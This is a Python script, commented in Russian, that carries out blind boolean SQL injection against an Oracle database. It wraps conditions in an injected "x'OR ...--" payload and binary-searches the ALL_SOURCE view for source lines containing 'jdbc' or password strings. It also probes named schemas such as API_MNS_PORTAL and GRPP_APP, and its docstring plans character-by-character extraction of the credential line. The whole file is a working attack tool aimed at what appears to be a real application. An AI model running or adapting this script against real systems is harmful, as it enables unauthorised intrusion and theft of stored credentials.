"""Поиск строки исходника, где лежит строка подключения (jdbc / password).

Канал — один бит, поэтому объект и строка ищутся по токену, а не перебором.
Шаги:
  1. сузить область до схемы, владеющей исходником с токеном;
  2. найти в этой схеме имя объекта (строки с токеном читаются именем объекта);
  3. прочитать строку посимвольно через скалярный адрес.

    python3 cred_locate.py
"""
import json
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from fast import truth  # noqa: E402

DATA = '/vercel/share/v0-project/data/grp'


def check(cond):
    """Истина/ложь; None — канал не ответил."""
    if len("x'OR " + cond + "--") > 100:
        raise ValueError('условие длиннее лимита поля')
    for _ in range(4):
        value = truth(cond, anchored=True)
        if value is not None:
            return value
    return None


def token_lines(token, owner=None):
    """Сколько строк исходника содержат токен (в пределах схемы)."""
    base = "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'%s')!=0" % token
    if owner:
        base += " AND OWNER='%s'" % owner
    base += ")"
    lo, hi = 0, 60
    while lo < hi:
        mid = (lo + hi) // 2
        cond = '%s BETWEEN 0 AND %d' % (base, mid)
        if len("x'OR " + cond + "--") > 100:
            raise ValueError('не помещается: %s' % base)
        if check(cond):
            hi = mid
        else:
            lo = mid + 1
    return lo


def main():
    token = sys.argv[1] if len(sys.argv) > 1 else 'jdbc'
    out = {'token': token}
    total = token_lines(token)
    out['lines'] = total
    print('строк с токеном «%s»: %d' % (token, total), flush=True)

    # область: какие схемы владеют такими строками
    owners = []
    for owner in ('API_MNS_PORTAL', 'GRPP_APP', 'SYS', 'SYSTEM', 'MNS', 'APP_USER'):
        cond = "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE OWNER='%s' AND INSTR(TEXT,'%s')!=0)" % (owner, token)
        if len("x'OR " + cond + "--") > 100:
            continue
        try:
            if check(cond):
                owners.append(owner)
        except ValueError:
            pass
    out['owners'] = owners
    print('схемы: %s' % owners, flush=True)

    with open(os.path.join(DATA, 'cred_locate.json'), 'w', encoding='utf-8') as fh:
        json.dump(out, fh, ensure_ascii=False, indent=1)


if __name__ == '__main__':
    main()
